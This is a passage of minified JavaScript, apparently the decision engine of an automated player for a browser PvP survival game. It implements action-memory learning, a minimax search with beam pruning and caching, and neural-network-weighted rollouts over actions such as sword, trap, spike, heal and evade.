    botLastTrapHealAt = 0, botOwnTraps = [], botOwnSpikes = [], botSaid1v1To = Object.create(null), botLastBotChatAt = 0, botLastClanLeaveAt = 0, botLastClanKickAt = 0, botTrainTargetId = -1, botTrainTargetName = "", botTrainTargetSetAt = 0, botTrainTargetExpiresAt = 0, botTrainTargetLastSeenAt = 0, botTrainSampleAt = 0, botTrainSamples = 0, botTrainSpikeSamples = 0, botTrainTrapSamples = 0, botTrainMeleeSamples = 0, botTrainRangedSamples = 0, botTrainLastHintAt = 0, botTrainLastHintType = "", botDeathClanJoinTimer = null, botLastResTotal = 0, botLastResZeroDeathAt = 0, botRejoinAfterFight = !1, botRejoinTargetId = -1, botRejoinPendingSince = 0, botRejoinOutRangeSince = 0, botLastSpikeCirclePenaltyAt = 0, botLastEmpEquipAt = 0, botLastEmpFallbackAt = 0, botLastEyeEquipAt = 0, botLastEyeUnequipAt = 0, botEyeScanUntil = 0, botEyeLearn = 0, botLastEyeLearnAt = 0, botEnemyTrapMemory = Object.create(null), botHadRangedThreat = !1, botEnemyNoHealSince = 0, botEnemyNoHealTargetId = -1, botEnemyNoHealConfirmedUntil = 0,
    botFightUtilityTargetId = -1, botFightTrapCount = 0, botFightSpikeCount = 0, botRecentTargets = Object.create(null), botWasAlive = !1, botMultiThreatId = -1, botMultiThreatSwitchAt = 0,
    botUtilityLearn = Object.create(null), botUtilitySeen = Object.create(null), botFightOutcomeEma = 0, botSpikeEvalContext = "", botTrapEvalContext = "", botEnemySkill = Object.create(null), botEnemyStyleLearn = Object.create(null), botEnemyStyleSeen = Object.create(null), botLastMemorySweepAt = 0, botLastMemorySaveAt = 0, botDeathTrace = [], botDeathStepLearn = Object.create(null), botDeathStepSeen = Object.create(null), botLastDeathTraceAt = 0, botDeathMemorySweepAt = 0,
    botBountyContract = null, botBountyLastChatAt = 0, botBountyQueuedChat = "", botBountyQueuedAt = 0,
    botActionMemory = Object.create(null), botActionPending = [], botActionLastRecordAt = 0, botActionLastRecordKey = "", botActionSweepAt = 0,
    botMinimaxMemory = Object.create(null), botMinimaxSeen = Object.create(null), botMinimaxCache = Object.create(null), botMinimaxCacheAt = 0, botMinimaxSweepAt = 0, botMinimaxLastDecision = null, botMinimaxLastDecisionAt = 0, botMinimaxLastTrainAt = 0, botMinimaxLastDistillAt = 0, botMinimaxLiveEvalKey = "", botMinimaxLiveEvalAt = 0, botMinimaxLiveEvalResult = null,
    botBodyguardProtectId = -1, botBodyguardSeenAt = 0, botBodyguardX = 0, botBodyguardY = 0, botBodyguardAt = 0, botBodyguardVx = 0, botBodyguardVy = 0, botBodyguardThreatId = -1, botBodyguardThreatSeenAt = 0, botBodyguardAggressorId = -1, botBodyguardAggressorUntil = 0, botBodyguardJoinAttemptAt = 0, botBodyguardProtectClan = "", botBodyguardFreeChaseUntil = 0, botBodyguardAvoidProtectId = -1;
var botScreenVisionEnabled = S.screenVision, botVisionLastScanAt = 0, botVisionTargetId = -1, botVisionTargetSeenAt = 0,
    botVisionMotion = 0, botVisionTargetScore = 0, botVisionTargetVisible = !1, botVisionLuma = null, botVisionPrevLuma = null,
    botNNModel = null, botNNEvalCacheKey = "", botNNEvalCache = null, botNNKnowledgeCacheAt = 0, botNNKnowledgeCache = new Float32Array(16), botNNDirty = !1, botNNSerializedCache = null,
    botNNLastSelfSyncAt = 0, botNNLastContext = "pvp", botNNLastStyle = "none", botNNLastActionHint = "none";
const BOT_VISION_W = 96;
const BOT_VISION_H = 54;
const BOT_VISION_SCAN_MS = 65;
var botVisionCanvas = document.createElement("canvas"), botVisionCtx = botVisionCanvas.getContext("2d", {willReadFrequently: !0}) || botVisionCanvas.getContext("2d");
botVisionCanvas.width = BOT_VISION_W, botVisionCanvas.height = BOT_VISION_H;
const BOT_MEMORY_KEY = "botSpikeMemoryV1";
const BOT_MEMORY_FALLBACK_KEYS = ["botSpikeMemory", "botMemoryV1", "botSelfLearningV1"];
const BOT_MEMORY_API_URL = window.location.hostname === "localhost" || window.location.hostname === "127.0.0.1" ? "/api/botMemory" : "http://localhost:8787/api/botMemory";
const botRemoteMemoryEnabled = window.location.protocol === "file:" || window.location.hostname === "localhost" || window.location.hostname === "127.0.0.1";
const BOT_ACTION_MEMORY_MAX_KEYS = 2600;
const BOT_ACTION_PENDING_MAX = 420;
const BOT_LEARN_INTENSITY = 2.15;
const BOT_LEARN_FAIL_BONUS = 2.2;
const BOT_STYLE_MEMORY_DECAY_ACTIVE = .9996;
const BOT_STYLE_MEMORY_DECAY_IDLE = .9986;
const BOT_DEATH_MEMORY_DECAY_ACTIVE = .99945;
const BOT_DEATH_MEMORY_DECAY_IDLE = .99835;
const BOT_ACTION_MEMORY_DECAY_SEEN = .99978;
const BOT_ACTION_MEMORY_DECAY_IDLE = .9978;
const BOT_MINIMAX_ACTIONS = ["sword", "trap", "spike", "boost", "bat", "musket", "heal", "food", "evade"];
const BOT_MINIMAX_DEPTH_MIN = 2;
const BOT_MINIMAX_DEPTH_MAX = 4;
const BOT_MINIMAX_BEAM = 5;
const BOT_MINIMAX_FUTURE_STEPS = 2;
const BOT_MINIMAX_FUTURE_BLEND = .22;
const BOT_MINIMAX_FUTURE_NN_WEIGHT = .52;
const BOT_MINIMAX_MEMORY_MAX_KEYS = 2200;
const BOT_MINIMAX_MEMORY_DECAY_SEEN = .99968;
const BOT_MINIMAX_MEMORY_DECAY_IDLE = .9972;
const BOT_MINIMAX_DISTILL_MIN_MS = 140;
const BOT_MINIMAX_DISTILL_TOP_K = 4;
const BOT_NN_ACTION_NAMES = ["sword", "trap", "spike", "boost", "bat", "musket", "heal", "food", "evade"];
const BOT_NN_PLAN_NAMES = ["balanced", "pressure", "control", "spike_rush", "trapper", "boost_chase", "anti_ranged", "finish", "defensive", "reset"];
const BOT_NN_ACTION_INDEX = {
    sword: 0,
    trap: 1,
    spike: 2,
    boost: 3,
    bat: 4,
    musket: 5,
    heal: 6,
    food: 7,
    evade: 8
};
const BOT_NN_PLAN_INDEX = {
    balanced: 0,
    pressure: 1,
    control: 2,
    spike_rush: 3,
    trapper: 4,
    boost_chase: 5,
    anti_ranged: 6,
    finish: 7,
    defensive: 8,
    reset: 9
};
const BOT_NN_INPUT_SIZE = 72;
const BOT_NN_H1_SIZE = 48;
const BOT_NN_H2_SIZE = 32;
const BOT_NN_H3_SIZE = 24;
const BOT_NN_ACTION_OFFSET = 1;
const BOT_NN_PLAN_OFFSET = BOT_NN_ACTION_OFFSET + BOT_NN_ACTION_NAMES.length;
const BOT_NN_OUTPUT_SIZE = BOT_NN_PLAN_OFFSET + BOT_NN_PLAN_NAMES.length;
const BOT_NN_LR = .0026;
const BOT_NN_MOMENTUM = .885;
const BOT_NN_L2 = .000075;
const BOT_NN_GRAD_CLIP = 1.65;
const BOT_NN_SELF_SYNC_MIN_MS = 120;
let botRemoteMemoryLoadTried = !1, botRemoteMemorySyncInFlight = !1, botRemoteMemoryLastAttemptAt = 0, botMemoryUpdatedAt = 0,
    botLoadedLocalMemory = !1, botMemoryBootFinalized = !1, botRemoteMemoryDisabled = !1, botRemoteMemoryFailCount = 0,
    botLastLearnStatsFightAt = 0, botLastLearnStatsPvpAt = 0,
    botLearnStats = {
        sessions: 0,
        pvpTicks: 0,
        fightsLogged: 0,
        fightWinSamples: 0,
        fightLoseSamples: 0,
        spikeSuccess: 0,
        spikeFail: 0,
        trapSuccess: 0,
        trapFail: 0,
        healGood: 0,
        healBad: 0,
        boostGood: 0,
        boostBad: 0
    };

function botStatClamp(J, Q = 0, Y = 1e9) {
    let $ = Number(J);
    if (!Number.isFinite($)) return Q;
    return Math.max(Q, Math.min(Y, Math.round($)))
}

function botStatBump(J, Q = 1) {
    if (!botLearnStats || !J) return !1;
    let Y = Number(botLearnStats[J] || 0), $ = botStatClamp(Y + Number(Q || 0), 0, 1e9);
    if ($ === Y) return !1;
    botLearnStats[J] = $;
    return !0
}

function botLearnAdaptiveScale(Q = 0, J = 0) {
    let Y = Number(Q), $ = Y > 0 ? 1 : Y < 0 ? -1 : 0, H = Number(J);
    if (!Number.isFinite(H) || H < 0) H = 0;
    H = Math.max(0, Math.min(6000, H));
    let F = Math.max(0, Number(botFightFailStreak) || 0), G = Math.max(0, Number(botFightSuccessStreak) || 0),
        q = Math.max(0, -(Number(botFightOutcomeEma) || 0)), K = Math.max(0, Number(botContinuousDamageLearn) || 0),
        B = 1 + Math.max(0, 1 - H / 900) * .35 + Math.max(0, botDangerLearn - 6) * .014,
        W = $ < 0 ? 1 + Math.min(1.35, F * .18 + q * .52) : 1,
        M = $ > 0 ? 1 + Math.min(.95, G * .1 + K * .007) : 1;
    return Math.max(.85, Math.min(4.9, B * W * M))
}

function botNormalizeFightAction(Q) {
    if (!Q) return "none";
    let J = String(Q).toLowerCase();
    if (J === "sniper") return "musket";
    if (J === "apple" || J === "cookie") return "food";
    return J
}

function botIsLearnablePvpAction(Q) {
    Q = botNormalizeFightAction(Q);
    return Q === "sword" || Q === "trap" || Q === "spike" || Q === "boost" || Q === "bat" || Q === "musket" || Q === "heal" || Q === "food" || Q === "evade"
}

function botNNRememberContext(Q = "none", J = "none", Y = "none") {
    if (Q && Q !== "none") botNNLastContext = String(Q);
    if (J && J !== "none") botNNLastStyle = String(J);
    let $ = botNormalizeFightAction(Y);
    if (botIsLearnablePvpAction($)) botNNLastActionHint = $
}

function botActionMemoryScore(Q) {
    if (!Q) return 0;
    let J = botActionMemory[Q];
    if (!J || typeof J !== "object") return 0;
    let Y = Number(J.score);
    if (!Number.isFinite(Y)) return 0;
    return Math.max(-40, Math.min(40, Y))
}

function botActionMemorySeen(Q) {
    if (!Q) return 0;
    let J = botActionMemory[Q];
    if (!J || typeof J !== "object") return 0;
    let Y = Number(J.seen);
    if (!Number.isFinite(Y) || Y <= 0) return 0;
    return Math.max(0, Math.min(6000, Y))
}

function botAdjustActionMemory(Q, J, Y = Date.now()) {
    if (!Q) return !1;
    let $ = Number(J);
    if (!Number.isFinite($) || $ === 0) return !1;
    $ = Math.max(-24, Math.min(24, $));
    let bL = $ < 0 ? BOT_LEARN_FAIL_BONUS : 1;
    $ = Math.max(-24, Math.min(24, $ * BOT_LEARN_INTENSITY * bL));
    let H = botActionMemory[Q];
    if (!H || typeof H !== "object") H = botActionMemory[Q] = {score: 0, seen: 0, win: 0, lose: 0, lastAt: 0};
    let F = Math.max(-40, Math.min(40, Number(H.score) || 0)), G = Math.max(0, Math.min(6000, Number(H.seen) || 0)),
        q = Math.max(0.16, 0.62 - G * .00135), K0 = botLearnAdaptiveScale($, G),
        K = Math.max(-40, Math.min(40, F * (1 - q) + $ * q * K0)), B = !1;
    if (Math.abs(K - F) > .001) H.score = K, B = !0;
    let W = Math.max(0, Math.min(6000, G + 1));
    if (W !== G) H.seen = W, B = !0;
    let M = Math.max(0, Math.min(6000, Number(H.win) || 0)), N = Math.max(0, Math.min(6000, Number(H.lose) || 0));
    if ($ > 1) {
        let O = Math.max(0, Math.min(6000, M + 1));
        if (O !== M) H.win = O, B = !0
    } else if ($ < -1) {
        let O = Math.max(0, Math.min(6000, N + 1));
        if (O !== N) H.lose = O, B = !0
    }
    let O = Number(Y);
    if (Number.isFinite(O) && O > 0 && H.lastAt !== O) H.lastAt = O, B = !0;
    if (Math.abs(Number(H.score) || 0) < .03 && (Number(H.seen) || 0) <= 1 && (Number(H.win) || 0) <= 0 && (Number(H.lose) || 0) <= 0) {
        delete botActionMemory[Q];
        return !0
    }
    return B
}

function botActionMemoryBias(Q, J) {
    let Y = botNormalizeFightAction(J);
    if (!botIsLearnablePvpAction(Y)) return 0;
    let $ = "pvp|a:" + Y, H = Q && Q !== "none" ? Q + "|a:" + Y : "", F = botActionMemoryScore($),
        G = H ? botActionMemoryScore(H) : 0, q = botActionMemorySeen($), K = H ? botActionMemorySeen(H) : 0,
        B0 = botActionMemory[$] || null, W0 = H ? botActionMemory[H] || null : null,
        M0 = B0 ? Math.max(0, Math.min(6000, Number(B0.win) || 0)) : 0, N0 = B0 ? Math.max(0, Math.min(6000, Number(B0.lose) || 0)) : 0,
        O0 = W0 ? Math.max(0, Math.min(6000, Number(W0.win) || 0)) : 0, b0 = W0 ? Math.max(0, Math.min(6000, Number(W0.lose) || 0)) : 0,
        b1 = H ? (O0 - b0) / (O0 + b0 + 3) * .62 + (M0 - N0) / (M0 + N0 + 3) * .38 : (M0 - N0) / (M0 + N0 + 3),
        b2 = H ? G * .66 + F * .34 : F, b3 = Math.min(1, (q + K) / 32), b4 = b2 * (.4 + b3 * .6),
        b5 = b1 > 0 ? 1 + Math.min(.38, b1 * .5) : Math.max(.66, 1 + b1 * .22), M = b4 * b5;
    return Math.max(-10, Math.min(10, M * .34))
}

function botApplyActionMemory(Q) {
    if (!Q || typeof Q !== "object" || Array.isArray(Q)) return;
    for (let J in Q) {
        let Y = Q[J];
        if (!Y || typeof Y !== "object" || Array.isArray(Y)) continue;
        let $ = Math.max(-40, Math.min(40, Number(Y.score) || 0)),
            H = Math.max(0, Math.min(6000, Number(Y.seen) || 0)),
            F = Math.max(0, Math.min(6000, Number(Y.win) || 0)),
            G = Math.max(0, Math.min(6000, Number(Y.lose) || 0)),
            q = Math.max(0, Math.min(9e13, Number(Y.lastAt) || 0));
        if (Math.abs($) < .03 && H <= 0 && F <= 0 && G <= 0) continue;
        botActionMemory[String(J)] = {score: $, seen: H, win: F, lose: G, lastAt: q}
    }
}

function botMinimaxClampUnit(Q) {
    let J = Number(Q);
    if (!Number.isFinite(J)) return 0;
    return Math.max(0, Math.min(1, J))
}

function botMinimaxClampSigned(Q, J = 1) {
    let Y = Number(Q), $ = Number(J);
    if (!Number.isFinite(Y)) return 0;
    if (!Number.isFinite($) || $ <= 0) $ = 1;
    return Math.max(-$, Math.min($, Y))
}

function botMinimaxBand(Q, J = 6) {
    let Y = Number(J);
    if (!Number.isFinite(Y) || Y <= 1) Y = 6;
    let $ = botMinimaxClampUnit(Q);
    return Math.max(0, Math.min(Y - 1, Math.floor($ * Y)))
}

function botMinimaxDistBand(Q) {
    let J = Number(Q);
    if (!Number.isFinite(J) || J <= 0) return 0;
    return J < 110 ? 0 : J < 170 ? 1 : J < 240 ? 2 : J < 330 ? 3 : J < 460 ? 4 : 5
}

function botMinimaxStateKey(Q) {
    if (!Q || typeof Q !== "object") return "none|0|0|0|0|0";
    let J = botMinimaxBand(Q.selfHp, 8), Y = botMinimaxBand(Q.enemyHp, 8), $ = botMinimaxDistBand(Q.dist),
        H = botMinimaxBand(Q.botTrapPressure, 5), F = botMinimaxBand(Q.enemyTrapPressure, 5),
        G = Math.max(0, Math.min(8, Math.floor((botMinimaxClampSigned(Q.momentum, 1) + 1) * 4))),
        q = Q.context && Q.context !== "none" ? String(Q.context).slice(0, 22) : "pvp",
        K = Q.style && Q.style !== "none" ? String(Q.style).slice(0, 22) : "none";
    return q + "|" + K + "|" + J + "|" + Y + "|" + $ + "|" + H + "|" + F + "|" + G
}

function botMinimaxEntryKey(Q, J) {
    let Y = botNormalizeFightAction(J);
    if (!botIsLearnablePvpAction(Y)) return "";
    return String(Q || "none") + "|a:" + Y
}

function botMinimaxMemoryBiasFromKey(Q, J) {
    let Y = botMinimaxEntryKey(Q, J);
    if (!Y) return 0;
    let $ = botMinimaxMemory[Y];
    if (!$ || typeof $ !== "object") return 0;
    let H = Math.max(-40, Math.min(40, Number($.score) || 0)),
        F = Math.max(0, Math.min(8000, Number($.seen) || 0)),
        G = Math.max(0, Math.min(6000, Number($.win) || 0)),
        q = Math.max(0, Math.min(6000, Number($.lose) || 0)),
        K = (G - q) / (G + q + 3), B = Math.min(1, F / 34),
        W = H * (.34 + B * .66) + K * 7.4;
    return Math.max(-10, Math.min(10, W * .26))
}

function botMinimaxAdjustMemory(Q, J, Y, $ = Date.now()) {
    let H = botMinimaxEntryKey(Q, J);
    if (!H) return !1;
    let F = Number(Y);
    if (!Number.isFinite(F) || F === 0) return !1;
    F = Math.max(-24, Math.min(24, F));
    let G = botMinimaxMemory[H];
    if (!G || typeof G !== "object") G = botMinimaxMemory[H] = {score: 0, seen: 0, win: 0, lose: 0, lastAt: 0};
    let q = Math.max(-40, Math.min(40, Number(G.score) || 0)), K = Math.max(0, Math.min(8000, Number(G.seen) || 0)),
        B = Math.max(0, Math.min(6000, Number(G.win) || 0)), W = Math.max(0, Math.min(6000, Number(G.lose) || 0)),
        M = botLearnAdaptiveScale(F, K), N = Math.max(0.12, 0.58 - K * .0011), O = q * (1 - N) + F * N * M,
        b0 = Math.max(-40, Math.min(40, O)), b1 = !1;
    if (Math.abs(b0 - q) > .001) G.score = b0, b1 = !0;
    let b2 = Math.max(0, Math.min(8000, K + 1));
    if (b2 !== K) G.seen = b2, b1 = !0;
    if (F > 1.2) {
        let b3 = Math.max(0, Math.min(6000, B + 1));
        if (b3 !== B) G.win = b3, b1 = !0
    } else if (F < -1.2) {
        let b3 = Math.max(0, Math.min(6000, W + 1));
        if (b3 !== W) G.lose = b3, b1 = !0
    }
    let b3 = Number($);
    if (Number.isFinite(b3) && b3 > 0 && G.lastAt !== b3) G.lastAt = b3, b1 = !0;
    if (Math.abs(Number(G.score) || 0) < .03 && (Number(G.seen) || 0) <= 1 && (Number(G.win) || 0) <= 0 && (Number(G.lose) || 0) <= 0) {
        delete botMinimaxMemory[H];
        if (H in botMinimaxSeen) delete botMinimaxSeen[H];
        return !0
    }
    if (b1) botMinimaxSeen[H] = Math.max(0, Math.min(8000, Number(botMinimaxSeen[H] || 0) + 1));
    return b1
}

function botMinimaxBuildState(Q) {
    let J = Q && typeof Q === "object" ? Q : {};
    return {
        selfHp: botMinimaxClampUnit(J.selfHp),
        enemyHp: botMinimaxClampUnit(J.enemyHp),
        dist: Math.max(70, Math.min(760, Number(J.dist) || 220)),
        botTrapPressure: botMinimaxClampUnit(J.botTrapPressure),
        enemyTrapPressure: botMinimaxClampUnit(J.enemyTrapPressure),
        momentum: botMinimaxClampSigned(J.momentum, 1),
        pressure: botMinimaxClampSigned(J.pressure, 1),
        context: J.context && J.context !== "none" ? String(J.context) : "pvp",
        style: J.style && J.style !== "none" ? String(J.style) : "none",
        plan: J.plan && J.plan !== "none" ? String(J.plan) : "balanced",
        nnActions: J.nnActions && typeof J.nnActions === "object" ? J.nnActions : Object.create(null),
        can: {
            sword: !!(J.can && J.can.sword),
            trap: !!(J.can && J.can.trap),
            spike: !!(J.can && J.can.spike),
            boost: !!(J.can && J.can.boost),
            bat: !!(J.can && J.can.bat),
            musket: !!(J.can && J.can.musket),
            heal: !!(J.can && J.can.heal),
            food: !!(J.can && J.can.food),
            evade: !!(J.can && J.can.evade)
        }
    }
}

function botMinimaxActionPrior(Q, J, Y = !0) {
    if (!Q) return 0;
    let $ = botNormalizeFightAction(J);
    if (!botIsLearnablePvpAction($)) return 0;
    let H = Number(Q.nnActions && Q.nnActions[$] || 0), F = Q.context && Q.context !== "none" ? Q.context : "pvp",
        G = botActionMemoryBias(F, $) + botUtilityLearnBias(F + "|a:" + $) * .76,
        q = Q.style && Q.style !== "none" ? botEnemyStyleLearnBias(Q.style + "|a:" + $) * .52 : 0,
        K = botMinimaxMemoryBiasFromKey(botMinimaxStateKey(Q), $) + botMinimaxMemoryBiasFromKey("ctx:" + F, $) * .72;
    if (Q.style && Q.style !== "none") K += botMinimaxMemoryBiasFromKey("sty:" + Q.style, $) * .58;
    let B = H * 3.5 + G * .9 + q + K * 1.1;
    return Math.max(-24, Math.min(24, Y ? B : -B * .9))
}

function botMinimaxApplyAction(Q, J, Y = !0) {
    let $ = {
        selfHp: Q.selfHp,
        enemyHp: Q.enemyHp,
        dist: Q.dist,
        botTrapPressure: Q.botTrapPressure,
        enemyTrapPressure: Q.enemyTrapPressure,
        momentum: Q.momentum,
        pressure: Q.pressure,
        context: Q.context,
        style: Q.style,
        plan: Q.plan,
        nnActions: Q.nnActions,
        can: Q.can
    };
    let H = botNormalizeFightAction(J), F = Math.max(0, Math.min(1, ($.dist - 85) / 520)), G = 1 - F, q = 0, K = 0, B = 0;
    if (H === "sword") q = .016 + G * .052 + (Y ? $.enemyTrapPressure : $.botTrapPressure) * .036, K = .005 + (Y ? $.botTrapPressure : $.enemyTrapPressure) * .026, $.dist = Math.max(75, $.dist - 14 - Math.max(0, q - .03) * 130);
    else if (H === "trap") q = .008 + G * .018, K = .004 + (Y ? $.botTrapPressure : $.enemyTrapPressure) * .011, $.dist = Math.max(78, $.dist - 8), Y ? $.enemyTrapPressure = botMinimaxClampUnit($.enemyTrapPressure + .34 + G * .12) : $.botTrapPressure = botMinimaxClampUnit($.botTrapPressure + .34 + G * .12);
    else if (H === "spike") q = .015 + G * .048 + (Y ? $.enemyTrapPressure : $.botTrapPressure) * .074, K = .008 + (Y ? $.botTrapPressure : $.enemyTrapPressure) * .02, $.dist = Math.max(74, $.dist - 12), Y ? $.enemyTrapPressure = botMinimaxClampUnit($.enemyTrapPressure * .72) : $.botTrapPressure = botMinimaxClampUnit($.botTrapPressure * .72);
    else if (H === "boost") q = .011 + G * .026 + (Y ? $.enemyTrapPressure : $.botTrapPressure) * .018, K = .007 + (Y ? $.botTrapPressure : $.enemyTrapPressure) * .018, $.dist = Math.max(72, $.dist - 60);
    else if (H === "bat") q = .013 + G * .032, K = .006 + (Y ? $.botTrapPressure : $.enemyTrapPressure) * .014, $.dist = Math.min(760, $.dist + 20);
    else if (H === "musket") q = .015 + F * .052 + (Y ? $.enemyTrapPressure : $.botTrapPressure) * .014, K = .003 + (Y ? $.botTrapPressure : $.enemyTrapPressure) * .012, $.dist = Math.min(760, $.dist + 8);
    else if (H === "heal" || H === "food") B = H === "heal" ? .065 : .05, $.dist = Math.min(760, $.dist + 24);
    else if (H === "evade") B = .018 + F * .028, $.dist = Math.min(760, $.dist + 34), Y ? $.botTrapPressure = botMinimaxClampUnit($.botTrapPressure * .72) : $.enemyTrapPressure = botMinimaxClampUnit($.enemyTrapPressure * .72);
    let W = q - K + B * .72;
    if (Y) {
        $.enemyHp = botMinimaxClampUnit($.enemyHp - q);
        $.selfHp = botMinimaxClampUnit($.selfHp - K + B);
        $.momentum = botMinimaxClampSigned($.momentum * .64 + W * 4.4, 1)
    } else {
        $.selfHp = botMinimaxClampUnit($.selfHp - q);
        $.enemyHp = botMinimaxClampUnit($.enemyHp - K + B);
        $.momentum = botMinimaxClampSigned($.momentum * .64 - W * 4.2, 1)
    }
    $.pressure = botMinimaxClampSigned($.pressure * .72 + (Y ? W : -W) * 2.7, 1);
    $.botTrapPressure = botMinimaxClampUnit($.botTrapPressure * .84);
    $.enemyTrapPressure = botMinimaxClampUnit($.enemyTrapPressure * .84);
    return $
}

function botMinimaxCandidateActions(Q, J = !0) {
    if (!Q) return ["sword"];
    if (J) {
        let Y = [];
        if (Q.can.heal && Q.selfHp < .96) Y.push("heal", "food");
        if (Q.can.sword) Y.push("sword");
        if (Q.can.trap) Y.push("trap");
        if (Q.can.spike) Y.push("spike");
        if (Q.can.boost) Y.push("boost");
        if (Q.can.bat && Q.dist < 210) Y.push("bat");
        if (Q.can.musket && Q.dist > 145) Y.push("musket");
        if (Q.can.evade) Y.push("evade");
        if (Q.nnActions && typeof Q.nnActions === "object") {
            let $ = "", H = -1e9, F = "", G = -1e9;
            for (let q = 0; q < BOT_MINIMAX_ACTIONS.length; q++) {
                let K = BOT_MINIMAX_ACTIONS[q];
                if (!Q.can[K]) continue;
                let B = Number(Q.nnActions[K] || 0);
                if (!Number.isFinite(B)) continue;
                if (B > H) F = $, G = H, $ = K, H = B; else if (B > G) F = K, G = B
            }
            if ($ && H > .08) if (Y.indexOf($) === -1) Y.unshift($); else {
                let q = Y.indexOf($);
                if (q > 0) Y.splice(q, 1), Y.unshift($)
            }
            if (F && G > .32 && Y.indexOf(F) === -1) Y.push(F)
        }
        if (Y.length === 0) Y.push("sword");
        return Y
    }
    let Y = ["sword"];
    if (Q.enemyHp < .88) Y.push("heal");
    if (Q.dist > 180) Y.push("musket", "boost");
    if (Q.dist < 240) Y.push("trap", "spike");
    if (Q.dist < 170) Y.push("bat");
    Y.push("evade");
    let $ = [];
    for (let H = 0; H < Y.length; H++) if ($.indexOf(Y[H]) === -1) $.push(Y[H]);
    return $
}

function botMinimaxScoreState(Q, J = "sword") {
    let Y = botMinimaxClampUnit(Q.selfHp), $ = botMinimaxClampUnit(Q.enemyHp), H = Math.max(0, Math.min(1, (Q.dist - 85) / 520)),
        F = 1 - H, G = (Y - $) * 245 + botMinimaxClampSigned(Q.momentum, 1) * 36 + botMinimaxClampSigned(Q.pressure, 1) * 26,
        q = (Q.enemyTrapPressure - Q.botTrapPressure) * 42 + botMinimaxActionPrior(Q, J, !0) * 1.55;
    if (J === "sword" || J === "spike" || J === "trap" || J === "bat") q += F * 20;
    else if (J === "musket" || J === "boost" || J === "evade") q += H * 17;
    if (Y < .34) q -= (0.34 - Y) * 145;
    if ($ < .26) q += (0.26 - $) * -10 + 26;
    return G + q
}

function botMinimaxSearch(Q, J, Y, $, H, F) {
    if (!Q) return 0;
    if (Q.enemyHp <= .01) return 960 + J * 18;
    if (Q.selfHp <= .01) return -960 - J * 18;
    if (J <= 0) return botMinimaxScoreState(Q, F);
    let G = botMinimaxStateKey(Q) + "|d" + J + "|m" + (H ? 1 : 0) + "|r:" + F;
    let q = botMinimaxCache[G];
    if (q && typeof q === "object" && Number.isFinite(q.score)) return q.score;
    let K = botMinimaxCandidateActions(Q, H), B = [];
    for (let W = 0; W < K.length; W++) {
        let M = K[W], N = botMinimaxApplyAction(Q, M, H), O = botMinimaxScoreState(N, F) + botMinimaxActionPrior(Q, M, H) * .8;
        B.push({action: M, state: N, seed: O})
    }
    B.sort((W, M) => H ? M.seed - W.seed : W.seed - M.seed);
    if (B.length > BOT_MINIMAX_BEAM) B.length = BOT_MINIMAX_BEAM;
    let W = H ? -1e9 : 1e9;
    for (let M = 0; M < B.length; M++) {
        let N = B[M], O = botMinimaxSearch(N.state, J - 1, Y, $, !H, F);
        if (H) {
            if (O > W) W = O;
            if (W > Y) Y = W
        } else {
            if (O < W) W = O;
            if (W < $) $ = W
        }
        if ($ <= Y) break
    }
    botMinimaxCache[G] = {score: W, at: Date.now()};
    return W
}

function botFutureProjectAction(Q, J, Y = "none", $ = "none") {
    let H = botNormalizeFightAction(J);
    if (!botIsLearnablePvpAction(H)) return {score: 0, tdHint: 0, steps: 0};
    let F = botMinimaxBuildState(Q), G = botMinimaxApplyAction(F, H, !0),
        q = Math.max(1, BOT_MINIMAX_FUTURE_STEPS | 0), K = 1;
    while (K < q && G.selfHp > .01 && G.enemyHp > .01) {
        let B = botMinimaxCandidateActions(G, !1), W = B.length ? B[0] : "sword", M = 1e9;
        for (let N = 0; N < B.length; N++) {
            let O = B[N], b0 = botMinimaxApplyAction(G, O, !1),
                b1 = botMinimaxScoreState(b0, H) + botMinimaxActionPrior(G, O, !1) * .55;
            if (b1 < M) M = b1, W = O
        }
        G = botMinimaxApplyAction(G, W, !1);
        if (G.selfHp <= .01 || G.enemyHp <= .01) break;
        let N = botMinimaxCandidateActions(G, !0), O = N.length ? N[0] : "sword", b0 = -1e9;
        for (let b1 = 0; b1 < N.length; b1++) {
            let b2 = N[b1], b3 = botMinimaxApplyAction(G, b2, !0),
                b4 = botMinimaxScoreState(b3, H) + botMinimaxActionPrior(G, b2, !0) * .7;
            if (b4 > b0) b0 = b4, O = b2
        }
        G = botMinimaxApplyAction(G, O, !0);
        K++
    }
    let B = botMinimaxScoreState(G, H), W = null;
    try {
        W = botNNEvaluateDecision({
            dist: G.dist,
            target: {
                id: Q && Q.target && Q.target.id !== void 0 ? Q.target.id : -1,
                health: G.enemyHp,
                item: Q && Q.target ? Q.target.item : null
            }
        }, Date.now(), Y && Y !== "none" ? Y : "pvp", $ && $ !== "none" ? $ : "none", {
            phase: "future_rollout",
            enemyNearTrap: G.enemyTrapPressure > .22
        })
    } catch (M) {
        W = null
    }
    let M = W && W.actions ? Number(W.actions[H] || 0) : 0, N = W ? Number(W.base || 0) : 0,
        O = B + M * BOT_MINIMAX_FUTURE_NN_WEIGHT * 42 + N * 14, b0 = botNNClampSigned((O - botMinimaxScoreState(F, H)) / 210);
    return {score: O, tdHint: b0, steps: K}
}

function botMinimaxChooseAction(Q) {
    let J = botMinimaxBuildState(Q), Y = BOT_MINIMAX_DEPTH_MIN;
    let $0 = Date.now(), H0 = botMinimaxStateKey(J) + "|p:" + (J.plan || "balanced") + "|d:" + botMinimaxDistBand(J.dist);
    if (H0 === botMinimaxLiveEvalKey && $0 - botMinimaxLiveEvalAt < 85 && botMinimaxLiveEvalResult) return botMinimaxLiveEvalResult;
    if (J.dist < 260) Y++;
    if (J.selfHp < .56 || J.enemyHp < .56) Y++;
    let nnTop = -1e9, nnSecond = -1e9;
    for (let q = 0; q < BOT_MINIMAX_ACTIONS.length; q++) {
        let K = BOT_MINIMAX_ACTIONS[q];
        if (!J.can[K]) continue;
        let B = Number(J.nnActions && J.nnActions[K] || 0);
        if (!Number.isFinite(B)) continue;
        if (B > nnTop) nnSecond = nnTop, nnTop = B; else if (B > nnSecond) nnSecond = B
    }
    let nnGap = Number.isFinite(nnTop) && Number.isFinite(nnSecond) ? nnTop - nnSecond : 0;
    if (nnGap < .12) Y++;
    else if (nnGap > .62 && Y > BOT_MINIMAX_DEPTH_MIN) Y--;
    Y = Math.max(BOT_MINIMAX_DEPTH_MIN, Math.min(BOT_MINIMAX_DEPTH_MAX, Y));
    let $ = botMinimaxCandidateActions(J, !0), H = "sword", F = -1e9, G = [];
    for (let q = 0; q < $.length; q++) {
        let K = $[q], B = botMinimaxApplyAction(J, K, !0),
            W = botMinimaxSearch(B, Y - 1, -1e9, 1e9, !1, K) + botMinimaxActionPrior(J, K, !0) * 1.2,
